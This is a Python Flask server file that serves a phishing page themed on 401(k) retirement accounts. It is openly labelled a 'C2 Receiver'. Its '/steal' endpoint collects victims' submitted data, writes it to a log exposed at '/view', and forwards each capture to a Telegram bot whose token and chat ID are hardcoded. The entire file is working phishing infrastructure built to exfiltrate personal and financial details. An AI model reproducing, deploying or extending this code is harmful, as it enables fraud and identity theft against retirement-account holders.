from flask import Flask, request, jsonify, send_from_directory
from datetime import datetime
import json
import os
import requests
import threading

app = Flask(__name__, static_folder='.', static_url_path='')

# TELEGRAM CONFIG
BOT_TOKEN = "8922474095:AAGRAlH-fWFHhxPE7wI-dsgYEMUG4V4BXoU"
CHAT_ID = "8374468402"

def send_telegram(message):
    """Send to Telegram"""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, json={
            'chat_id': CHAT_ID,
            'text': message[:4096],
            'parse_mode': 'HTML'
        }, timeout=5)
    except:
        pass  # Silent fail

def format_capture(data, step):
    """Format captured data for Telegram"""
    msg = f"🔐 <b>401(k) CAPTURE #{step}</b>\n"
    msg += f"⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    msg += f"{'─'*30}\n"
    
    for key, value in data.items():
        if value:
            # Clean up key names for display
            display_key = key.replace('_', ' ').title()
            msg += f"📌 {display_key}: {value}\n"
    
    return msg

@app.route('/')
def serve_index():
    """Serve the phishing page"""
    return send_from_directory('.', 'index.html')

@app.route('/steal', methods=['POST', 'OPTIONS'])
def steal():
    if request.method == 'OPTIONS':
        return '', 200
    
    try:
        data = request.get_json(force=True)
    except:
        return jsonify({"error": "Invalid data"}), 400
    
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    # Log to file (Render has ephemeral storage, but good for debugging)
    with open('/tmp/captured_data.txt', 'a') as f:
        f.write(f"\n{'='*50}\n")
        f.write(f"[{timestamp}] CAPTURE\n")
        f.write(f"{'='*50}\n")
        for key, value in data.items():
            f.write(f"{key}: {value}\n")
        f.write("\n")
    
    # Print to console (visible in Render logs)
    print(f"\n[{timestamp}] CAPTURED:")
    for key, value in data.items():
        if key == 'data' and isinstance(value, dict):
            for k, v in value.items():
                print(f"  {k}: {v}")
        else:
            print(f"  {key}: {value}")
    print("-" * 40)
    
    # Send to Telegram (async so it doesn't block response)
    step = data.get('step', 1)
    capture_data = data.get('data', {})
    msg = format_capture(capture_data, step)
    
    thread = threading.Thread(target=send_telegram, args=(msg,))
    thread.daemon = True
    thread.start()
    
    # Also send raw JSON as backup
    raw_msg = f"📦 <b>Raw JSON</b>\n<code>{json.dumps(data, indent=2)}</code>"
    thread2 = threading.Thread(target=send_telegram, args=(raw_msg,))
    thread2.daemon = True
    thread2.start()
    
    return jsonify({"status": "received"}), 200

@app.route('/view', methods=['GET'])
def view():
    """View captured data in browser"""
    if os.path.exists('/tmp/captured_data.txt'):
        with open('/tmp/captured_data.txt', 'r') as f:
            return f.read().replace('\n', '<br>')
    return "No data yet."

@app.route('/clear', methods=['POST'])
def clear():
    """Clear captured data"""
    if os.path.exists('/tmp/captured_data.txt'):
        os.remove('/tmp/captured_data.txt')
    return jsonify({"status": "cleared"}), 200

@app.route('/telegram-test', methods=['GET'])
def test_telegram():
    """Test Telegram connection"""
    send_telegram("✅ <b>401(k) Receiver Online</b>\nRender hosting active!\nURL: https://your-app.onrender.com")
    return jsonify({"status": "test sent"}), 200

if __name__ == '__main__':
    print("[+] 401(k) C2 Receiver running on port 8080")
    print("[+] Serving index.html at http://localhost:8080")
    print("[+] Captured data: http://localhost:8080/view")
    print("[+] Telegram integration ACTIVE")
    app.run(host='0.0.0.0', port=8080, debug=False)
